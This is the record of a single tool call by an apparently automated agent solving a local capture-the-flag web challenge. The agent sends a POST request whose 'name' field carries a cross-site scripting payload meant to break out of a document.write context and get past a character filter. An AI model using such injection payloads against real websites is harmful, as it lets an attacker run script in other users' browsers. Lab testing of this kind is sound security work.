# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证不含a/c的payload是否被写入document.write上下文并返回flag","directly_call_identifier":"post_no_filter_prompt_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name=\";prompt('XSS');//","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32793/page"}}
```

